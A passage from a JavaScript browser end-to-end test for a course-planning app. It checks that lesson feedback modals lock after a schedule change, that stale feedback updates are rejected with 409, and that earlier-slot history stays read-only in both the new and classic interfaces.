            schedule: { format: 'csv', path: 'schedules/calc1.csv' },
            topics: { '1.1': 'Limits', '1.2': 'Continuity', '2.1': 'Derivatives' }
          }
        ],
        projection: {
          enabled: true,
          static_only: true,
          allow_sandboxed_active_decks: false,
          decks_glob: 'courses/**/projection/**/BUILD.json',
          student_grants_file: '.teachinghub/student_projection_grants.json'
        }
      }, null, 2) + '\n',
      'utf8'
    );

    const hub = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());
    const pageErrors = [];
    chrome.client.on('Runtime.exceptionThrown', (p) => pageErrors.push(JSON.stringify(p)));
    chrome.client.on('Log.entryAdded', (p) => {
      if (p.entry && p.entry.level === 'error') pageErrors.push(JSON.stringify(p.entry));
    });

    const baseUrl = `http://127.0.0.1:${hub.hubPort}`;
    const sameOrigin = {
      Origin: baseUrl,
      'Sec-Fetch-Site': 'same-origin',
      'Content-Type': 'application/json'
    };
    const waitUntil = async (expr, timeoutMs = 6000) => {
      const deadline = Date.now() + timeoutMs;
      let last;
      while (Date.now() < deadline) {
        try {
          last = await chrome.client.evaluate(expr);
          if (last) return last;
        } catch (_) {}
        await sleep(100);
      }
      throw new Error(`Timed out waiting for condition: ${expr} (last=${JSON.stringify(last)})`);
    };

    // === P1-1a: Open Limits modal, enter draft, change slot to Continuity on disk, press Cmd+Shift+R ===
    await navigateAndWait(chrome.client, `${baseUrl}/?view=ops`);
    await waitUntil(`Boolean(document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"]'))`);
    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('.opcard[data-lesson-id="${derivedLessonId}"] .opact button'));
      btns[btns.length - 1]?.click();
    })()`);
    await waitUntil(`document.getElementById('fbmodal')?.classList.contains('show') && Boolean(document.getElementById('btn-grant-handout'))`);

    await chrome.client.evaluate(`(() => {
      document.getElementById('fbactual').value = 'Limits draft must NOT write to Continuity';
    })()`);

    // Change same slot on disk from Limits -> Continuity, then trigger shortcut Cmd+Shift+R in current page.
    writeSchedule('Continuity', '1.2');
    await chrome.client.evaluate(`(() => {
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'r', metaKey: true, shiftKey: true, bubbles: true, cancelable: true }));
    })()`);

    const lockedState = await waitUntil(`(() => {
      const banner = document.getElementById('fb-drift-banner');
      if (!banner || banner.hidden) return null;
      return {
        sub: document.getElementById('fbsub')?.textContent || '',
        bannerText: banner.textContent || '',
        draftValue: document.getElementById('fbactual')?.value || '',
        draftReadOnly: Boolean(document.getElementById('fbactual')?.readOnly),
        saveDisabled: Boolean(document.getElementById('fbsave')?.disabled),
        readyDisabled: Boolean(document.getElementById('fb-chk-ready')?.disabled),
        printedDisabled: Boolean(document.getElementById('fb-chk-printed')?.disabled),
        hasGrantBtn: Boolean(document.getElementById('btn-grant-handout')),
        hasRevokeBtn: Boolean(document.getElementById('btn-revoke-handout')),
        hasCopyDraftBtn: Boolean(document.getElementById('fb-copy-draft-btn'))
      };
    })()`);
    assert.ok(lockedState.sub.includes('Limits'), 'Stale modal title must stay on Limits');
    assert.ok(lockedState.bannerText.includes('Continuity'), 'Drift banner must explain new slot Continuity');
    assert.equal(lockedState.draftValue, 'Limits draft must NOT write to Continuity', 'Draft text must remain retrievable');
    assert.equal(lockedState.draftReadOnly, true);
    assert.equal(lockedState.saveDisabled, true, 'Save must be disabled on drifted modal');
    assert.equal(lockedState.readyDisabled, true, 'Ready toggle must be disabled on drifted modal');
    assert.equal(lockedState.printedDisabled, true, 'Printed toggle must be disabled on drifted modal');
    assert.equal(lockedState.hasGrantBtn, false, 'Handout grant button must be removed on drifted modal');
    assert.equal(lockedState.hasRevokeBtn, false);
    assert.equal(lockedState.hasCopyDraftBtn, true);

    // Programmatic save & print calls from drifted modal must fail closed with zero writes to Continuity.
    const blockedCalls = await chrome.client.evaluate(`(async () => {
      const sOk = await saveFeedback();
      const pOk = await setLessonPrintState('CALC1', ${JSON.stringify(derivedLessonId)}, { printed: true }, { fromModal: true });
      return { sOk, pOk };
    })()`);
    assert.equal(blockedCalls.sOk, false);
    assert.equal(blockedCalls.pOk, false);
    const opsAfterBlocked = await (await fetch(`${baseUrl}/api/operations`)).json();
    assert.equal(opsAfterBlocked.operations.feedback.length, 0, 'Drifted modal must write 0 feedback entries');
    assert.deepEqual(opsAfterBlocked.operations.print_state, {}, 'Drifted modal must write 0 print records');

    // Explicit discard closes drifted modal; reopening Continuity shows Continuity title, materials & saves to Continuity!
    await chrome.client.evaluate(`document.getElementById('fbcancel')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show')`);
    await chrome.client.evaluate(`document.getElementById('feedbackactionconfirm')?.click()`);
    await waitUntil(`!document.getElementById('fbmodal')?.classList.contains('show')`);

    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('.opcard[data-lesson-id="${derivedLessonId}"] .opact button'));
      btns[btns.length - 1]?.click();
    })()`);
    const contModal = await waitUntil(`(() => {
      const m = document.getElementById('fbmodal');
      if (!m || !m.classList.contains('show')) return null;
      return {
        sub: document.getElementById('fbsub')?.textContent || '',
        mats: document.getElementById('fb-materials')?.textContent || '',
        saveDisabled: Boolean(document.getElementById('fbsave')?.disabled),
        bannerHidden: Boolean(document.getElementById('fb-drift-banner')?.hidden)
      };
    })()`);
    assert.ok(contModal.sub.includes('Continuity'));
    assert.ok(contModal.mats.includes('1.2_Continuity_Student.pdf'));
    assert.equal(contModal.saveDisabled, false);
    assert.equal(contModal.bannerHidden, true);

    // === P1-1b: Same-fingerprint normal rebuild keeps modal unlocked & draft saveable! ===
    await chrome.client.evaluate(`(() => {
      document.getElementById('fbactual').value = 'Continuity draft across same-fingerprint rebuild';
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'r', metaKey: true, shiftKey: true, bubbles: true, cancelable: true }));
    })()`);
    await waitUntil(`(document.getElementById('toast')?.textContent || '').includes('索引已重建完成')`);
    const sameShaState = await chrome.client.evaluate(`({
      bannerHidden: Boolean(document.getElementById('fb-drift-banner')?.hidden),
      saveDisabled: Boolean(document.getElementById('fbsave')?.disabled),
      draftValue: document.getElementById('fbactual')?.value || ''
    })`);
    assert.equal(sameShaState.bannerHidden, true, 'Same-fingerprint rebuild must NOT lock modal');
    assert.equal(sameShaState.saveDisabled, false);
    assert.equal(sameShaState.draftValue, 'Continuity draft across same-fingerprint rebuild');

    await chrome.client.evaluate(`document.getElementById('fbsave')?.click()`);
    await waitUntil(`(document.getElementById('fbcurrent')?.textContent || '').includes('Continuity draft across same-fingerprint rebuild')`);

    // Add a second Continuity entry & mark it addressed with evidence (for P1-2 reopen test), plus a course-level entry.
    await chrome.client.evaluate(`(() => {
      document.getElementById('fbactual').value = 'Continuity addressed entry';
      document.getElementById('fbsave')?.click();
    })()`);
    await waitUntil(`document.querySelectorAll('#fbcurrent .fb-entry').length === 2`);
    await chrome.client.evaluate(`document.querySelector('#fbcurrent .fb-entry button.soft')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show') && !document.getElementById('feedbackactionfield')?.hidden`);
    await chrome.client.evaluate(`(() => {
      document.getElementById('feedbackactionvalue').value = 'orig_continuity_evidence.pdf';
      document.getElementById('feedbackactionconfirm')?.click();
    })()`);
    await waitUntil(`(document.getElementById('fbcurrent')?.textContent || '').includes('orig_continuity_evidence.pdf')`);

    const courseFbRes = await fetch(`${baseUrl}/api/feedback`, {
      method: 'POST',
      headers: sameOrigin,
      body: JSON.stringify({ course_id: 'CALC1', scope: 'course', status: 'open', note: 'Course rule still editable' })
    });
    assert.equal(courseFbRes.status, 200);
    const courseFbId = (await courseFbRes.json()).entry.id;

    // Capture the 2 Continuity entry IDs (one open, one addressed with orig_continuity_evidence.pdf).
    const opsBeforeP12 = await (await fetch(`${baseUrl}/api/operations`)).json();
    const contOpenFb = opsBeforeP12.operations.feedback.find((e) => e.scope === 'lesson' && e.status === 'open');
    const contAddrFb = opsBeforeP12.operations.feedback.find((e) => e.scope === 'lesson' && e.status === 'addressed');
    assert.ok(contOpenFb && contAddrFb);

    // === P1-2: Another window reschedules Continuity -> Derivatives and rebuilds; stale modal tries Decline, Address+Evidence, and Reopen! ===
    // Test 1 (in live open stale modal): click Decline on open entry -> 409 STALE_SLOT_CONTENT_DRIFT, modal locks, history untouched!
    writeSchedule('Derivatives', '2.1');
    const rbOtherWin = await fetch(`${baseUrl}/api/rebuild`, { method: 'POST', headers: sameOrigin, body: '{}' });
    assert.equal(rbOtherWin.status, 200);

    await chrome.client.evaluate(`(() => {
      const openCard = document.querySelector('#fbcurrent .fb-entry[data-fb-status="open"]');
      openCard?.querySelector('.fb-entry-acts button')?.click();
    })()`);
    await waitUntil(`!document.getElementById('fb-drift-banner')?.hidden`);

    // Verify stale modal is now locked; also verify stale-fingerprint Address+Evidence and Reopen against server both fail 409 and preserve status/evidence!
    const opsAfterDecline = await (await fetch(`${baseUrl}/api/operations`)).json();
    const byId1 = Object.fromEntries(opsAfterDecline.operations.feedback.map((e) => [e.id, e]));
    assert.equal(byId1[contOpenFb.id].status, 'open', 'Stale modal Decline must NOT change historical entry status');
    assert.equal(byId1[contOpenFb.id].addressed_by, undefined);
    assert.equal(byId1[contAddrFb.id].status, 'addressed');
    assert.equal(byId1[contAddrFb.id].addressed_by, 'orig_continuity_evidence.pdf');

    // Test 2 & 3: both stale-sha calls AND omitted-field calls (Decline / Address+Evidence / Reopen) must return 409 and preserve history!
    for (const staleReq of [
      {
        id: contOpenFb.id,
        course_id: 'CALC1',
        scope: 'lesson',
        lesson_id: derivedLessonId,
        status: 'addressed',
        addressed_by: 'stale_bad_evidence.pdf',
        lesson_content_sha256: contOpenFb.lesson_content_sha256,
        expected_lesson_id_source: 'slot_derived'
      },
      {
        id: contOpenFb.id,
        course_id: 'CALC1',
        scope: 'lesson',
        lesson_id: derivedLessonId,
        status: 'declined'
      },
      {
        id: contOpenFb.id,
        course_id: 'CALC1',
        scope: 'lesson',
        lesson_id: derivedLessonId,
        status: 'addressed',
        addressed_by: 'omitted_sha_bad_evidence.pdf'
      },
      {
        id: contAddrFb.id,
        course_id: 'CALC1',
        scope: 'lesson',
        lesson_id: derivedLessonId,
        status: 'open',
        addressed_by: null,
        lesson_content_sha256: contAddrFb.lesson_content_sha256,
        expected_lesson_id_source: 'slot_derived'
      },
      {
        id: contAddrFb.id,
        course_id: 'CALC1',
        scope: 'lesson',
        lesson_id: derivedLessonId,
        status: 'open'
      }
    ]) {
      const r = await fetch(`${baseUrl}/api/feedback`, {
        method: 'POST',
        headers: sameOrigin,
        body: JSON.stringify(staleReq)
      });
      assert.equal(r.status, 409, `Expected 409 for stale/omitted request ${JSON.stringify(staleReq)}, got ${r.status}`);
    }
    const opsAfterAllStale = await (await fetch(`${baseUrl}/api/operations`)).json();
    const byId2 = Object.fromEntries(opsAfterAllStale.operations.feedback.map((e) => [e.id, e]));
    assert.equal(byId2[contOpenFb.id].status, 'open');
    assert.equal(byId2[contOpenFb.id].addressed_by, undefined);
    assert.equal(byId2[contAddrFb.id].status, 'addressed');
    assert.equal(byId2[contAddrFb.id].addressed_by, 'orig_continuity_evidence.pdf');

    // Close locked modal, reload -> check new UI Ops & QA renders prior-slot feedback strictly read-only!
    await chrome.client.evaluate(`document.getElementById('fbcancel')?.click()`);
    await waitUntil(`!document.getElementById('fbmodal')?.classList.contains('show')`);
    await navigateAndWait(chrome.client, `${baseUrl}/?view=ops`);
    await waitUntil(`(document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"]')?.textContent || '').includes('Derivatives')`);

    // Switch #ops-feedback-section to "全部" so both open and addressed historical Continuity records are visible.
    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('#ops-feedback-section .ops-fb-tools button'));
      const allBtn = btns.find((b) => (b.textContent || '').includes('全部'));
      allBtn?.click();
    })()`);
    await waitUntil(`Boolean(document.querySelector('#ops-feedback-section .fb-entry[data-fb-id="${contAddrFb.id}"]'))`);
    const newUiOpsReadonly = await chrome.client.evaluate(`(() => {
      const inspect = (id) => {
        const el = document.querySelector('#ops-feedback-section .fb-entry[data-fb-id="' + id + '"]');
        return el ? {
          priorReadonly: el.getAttribute('data-prior-readonly'),
          buttonCount: el.querySelectorAll('button').length,
          text: el.textContent || ''
        } : null;
      };
      return {
        contOpen: inspect(${JSON.stringify(contOpenFb.id)}),
        contAddr: inspect(${JSON.stringify(contAddrFb.id)}),
        courseFb: inspect(${JSON.stringify(courseFbId)})
      };
    })()`);
    assert.equal(newUiOpsReadonly.contOpen?.priorReadonly, '1');
    assert.equal(newUiOpsReadonly.contOpen?.buttonCount, 0, 'New UI Prep & QA must render prior-slot open feedback read-only with 0 buttons');
    assert.ok(newUiOpsReadonly.contOpen?.text.includes('调课前历史（只读）'));
    assert.equal(newUiOpsReadonly.contAddr?.priorReadonly, '1');
    assert.equal(newUiOpsReadonly.contAddr?.buttonCount, 0, 'New UI Prep & QA must render prior-slot addressed feedback read-only with 0 buttons');
    assert.ok(newUiOpsReadonly.contAddr?.text.includes('orig_continuity_evidence.pdf'));
    assert.equal(newUiOpsReadonly.courseFb?.priorReadonly, null);
    assert.ok(newUiOpsReadonly.courseFb?.buttonCount > 0, 'Course-level feedback must remain editable in Prep & QA');

    // Open new Derivatives lesson modal: verify #modal-history-records preserves evidence read-only, and new Derivatives feedback updates cleanly!
    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('.opcard[data-lesson-id="${derivedLessonId}"] .opact button'));
      btns[btns.length - 1]?.click();
    })()`);
    await waitUntil(`document.getElementById('fbmodal')?.classList.contains('show')`);
    const newUiModalHistory = await chrome.client.evaluate(`(() => {
      const box = document.getElementById('modal-history-records');
      if (box) box.open = true;
      return {
        hidden: Boolean(box?.hidden),
        buttonCount: box ? box.querySelectorAll('button,select').length : -1,
        text: box?.textContent || ''
      };
    })()`);
    assert.equal(newUiModalHistory.hidden, false);
    assert.equal(newUiModalHistory.buttonCount, 0);
    assert.ok(newUiModalHistory.text.includes('orig_continuity_evidence.pdf'));

    await chrome.client.evaluate(`(() => {
      document.getElementById('fbactual').value = 'Derivatives current feedback';
      document.getElementById('fbsave')?.click();
    })()`);
    await waitUntil(`(document.getElementById('fbcurrent')?.textContent || '').includes('Derivatives current feedback')`);
    await chrome.client.evaluate(`document.querySelector('#fbcurrent .fb-entry button.soft')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show')`);
    await chrome.client.evaluate(`(() => {
      document.getElementById('feedbackactionvalue').value = 'deriv_v2.pdf';
      document.getElementById('feedbackactionconfirm')?.click();
    })()`);
    await waitUntil(`(document.getElementById('fbcurrent')?.textContent || '').includes('deriv_v2.pdf')`);
    await chrome.client.evaluate(`document.getElementById('fbcancel')?.click()`);
    await waitUntil(`!document.getElementById('fbmodal')?.classList.contains('show')`);

    const opsWithDeriv = await (await fetch(`${baseUrl}/api/operations`)).json();
    const derivFb = opsWithDeriv.operations.feedback.find(
      (e) => e.scope === 'lesson' && e.misconception === 'Derivatives current feedback'
    );
    assert.ok(derivFb && derivFb.status === 'addressed' && derivFb.addressed_by === 'deriv_v2.pdf');

    // Course-level feedback updates cleanly via #gfmodal!
    await chrome.client.evaluate(`document.getElementById('gf-menu-trigger')?.click()`);
    await waitUntil(`Boolean(document.querySelector('.popover [data-gf-course="CALC1"]'))`);
    await chrome.client.evaluate(`document.querySelector('.popover [data-gf-course="CALC1"]')?.click()`);
    await waitUntil(`document.getElementById('gfmodal')?.classList.contains('show') && Boolean(document.querySelector('#gfexisting .gfitem[data-gf-id="${courseFbId}"] button.soft'))`);
    await chrome.client.evaluate(`document.querySelector('#gfexisting .gfitem[data-gf-id="${courseFbId}"] button.soft')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show')`);
    await chrome.client.evaluate(`(() => {
      document.getElementById('feedbackactionvalue').value = 'course_rule_ev';
      document.getElementById('feedbackactionconfirm')?.click();
    })()`);
    await waitUntil(`(document.getElementById('gfexisting')?.textContent || '').includes('course_rule_ev')`);

    // === R3 Classic UI (/classic): prior-slot historical feedback is strictly read-only in Operations AND Lesson Modal;
    //     current Derivatives lesson & course feedback still update normally via Classic! ===
    await navigateAndWait(chrome.client, `${baseUrl}/classic`);
    await waitUntil(`Boolean(document.getElementById('nav-operations'))`);
    await chrome.client.evaluate(`document.getElementById('nav-operations')?.click()`);
    await waitUntil(`Boolean(document.querySelector('.row-item[data-fb-id="${contAddrFb.id}"]'))`);

    const classicOpsState = await chrome.client.evaluate(`(() => {
      const inspect = (id) => {
        const el = document.querySelector('.row-item[data-fb-id="' + id + '"]');
        const sel = el ? el.querySelector('select[data-ops-fb]') : null;
        return el ? {
          priorReadonly: el.getAttribute('data-prior-readonly'),
          selectCount: el.querySelectorAll('select').length,
          selectValue: sel ? sel.value : null,
          text: el.textContent || ''
        } : null;
      };
      return {
        contOpen: inspect(${JSON.stringify(contOpenFb.id)}),
        contAddr: inspect(${JSON.stringify(contAddrFb.id)}),
        deriv: inspect(${JSON.stringify(derivFb.id)}),
        course: inspect(${JSON.stringify(courseFbId)})
      };
    })()`);
    assert.equal(classicOpsState.contOpen?.priorReadonly, '1');
    assert.equal(classicOpsState.contOpen?.selectCount, 0, 'Classic Operations must render prior-slot open feedback strictly read-only with 0 selects');
    assert.ok(classicOpsState.contOpen?.text.includes('调课前历史（只读）'));
    assert.equal(classicOpsState.contAddr?.priorReadonly, '1');
    assert.equal(classicOpsState.contAddr?.selectCount, 0, 'Classic Operations must render prior-slot addressed feedback strictly read-only with 0 selects');
    assert.ok(classicOpsState.contAddr?.text.includes('orig_continuity_evidence.pdf'));
    assert.equal(classicOpsState.deriv?.priorReadonly, null);
    assert.equal(classicOpsState.deriv?.selectCount, 1, 'Current Derivatives lesson feedback must stay editable in Classic');
    assert.equal(classicOpsState.course?.priorReadonly, null);
    assert.equal(classicOpsState.course?.selectCount, 1, 'Course-level feedback must stay editable in Classic');

    // Update current Derivatives feedback & course-level feedback from Classic Operations (proving Classic still works cleanly with fingerprint).
    await chrome.client.evaluate(`(() => {
      const sel = document.querySelector('select[data-ops-fb="${derivFb.id}"]');
      if (sel) {
        sel.value = 'declined';
        sel.dispatchEvent(new Event('change', { bubbles: true }));
      }
    })()`);
    await waitUntil(`document.querySelector('.row-item[data-fb-id="${derivFb.id}"]')?.getAttribute('data-fb-status') === 'declined'`);
    await chrome.client.evaluate(`(() => {
      const sel = document.querySelector('select[data-ops-fb="${courseFbId}"]');
      if (sel) {
        sel.value = 'open';
        sel.dispatchEvent(new Event('change', { bubbles: true }));
      }
    })()`);
    await waitUntil(`document.querySelector('.row-item[data-fb-id="${courseFbId}"]')?.getAttribute('data-fb-status') === 'open'`);

    // Check Classic Calendar lesson modal #modal-history-records preserves evidence read-only with 0 selects,
    // and current Derivatives feedback status <select data-fb-status> also works with fingerprint metadata.
    await chrome.client.evaluate(`(() => {
      document.getElementById('nav-calendar')?.click();
      for (let i = 0; i < 2; i++) {
        if (document.querySelector('.lesson-card[data-lesson-id="${derivedLessonId}"]')) break;
        document.getElementById('cal-next')?.click();
      }
    })()`);
    await waitUntil(`Boolean(document.querySelector('.lesson-card[data-lesson-id="${derivedLessonId}"]'))`);
    await chrome.client.evaluate(`document.querySelector('.lesson-card[data-lesson-id="${derivedLessonId}"]')?.click()`);
    await waitUntil(`Boolean(document.getElementById('modal-history-records'))`);
    const classicModalHistory = await chrome.client.evaluate(`(() => {
      const box = document.getElementById('modal-history-records');
      if (box) box.open = true;
      return {
        selectCount: box ? box.querySelectorAll('select,button').length : -1,
        text: box?.textContent || ''
      };
    })()`);
    assert.equal(classicModalHistory.selectCount, 0);
    assert.ok(classicModalHistory.text.includes('orig_continuity_evidence.pdf'));

    await chrome.client.evaluate(`(() => {
      const sel = document.querySelector('select[data-fb-status="${derivFb.id}"]');
      if (sel) {
        sel.value = 'addressed';
        sel.dispatchEvent(new Event('change', { bubbles: true }));
      }
    })()`);
    await waitUntil(`document.querySelector('#modal-body .row-item[data-fb-id="${derivFb.id}"]')?.getAttribute('data-fb-status') === 'addressed'`);

    // Final backend ledger check: historical Continuity entries & evidence remained 100% untouched across both new UI and Classic!
    const opsFinal = await (await fetch(`${baseUrl}/api/operations`)).json();
    const byIdFinal = Object.fromEntries(opsFinal.operations.feedback.map((e) => [e.id, e]));
    assert.equal(byIdFinal[contOpenFb.id].status, 'open');
    assert.equal(byIdFinal[contOpenFb.id].addressed_by, undefined);
    assert.equal(byIdFinal[contAddrFb.id].status, 'addressed');
    assert.equal(byIdFinal[contAddrFb.id].addressed_by, 'orig_continuity_evidence.pdf');
    assert.equal(byIdFinal[derivFb.id].status, 'addressed');
    assert.equal(byIdFinal[courseFbId].status, 'open');

    const unexpectedErrors = pageErrors.filter((raw) => {
      try {
        const parsed = JSON.parse(raw);
        return !(
          parsed &&
          parsed.source === 'network' &&
          typeof parsed.text === 'string' &&
          parsed.text.includes('409') &&
          typeof parsed.url === 'string' &&
          parsed.url.endsWith('/api/feedback')
        );
      } catch (_) {
        return true;
      }
    });
    assert.equal(pageErrors.length - unexpectedErrors.length, 1, 'Expected exactly 1 intentional 409 Conflict network log from stale modal Decline test');
    assert.deepEqual(unexpectedErrors, [], `Expected 0 unexpected errors in Step 3 R3 E2E, got: ${unexpectedErrors.join('; ')}`);
  });
});
}

module.exports = { withCleanup, stopProcess };
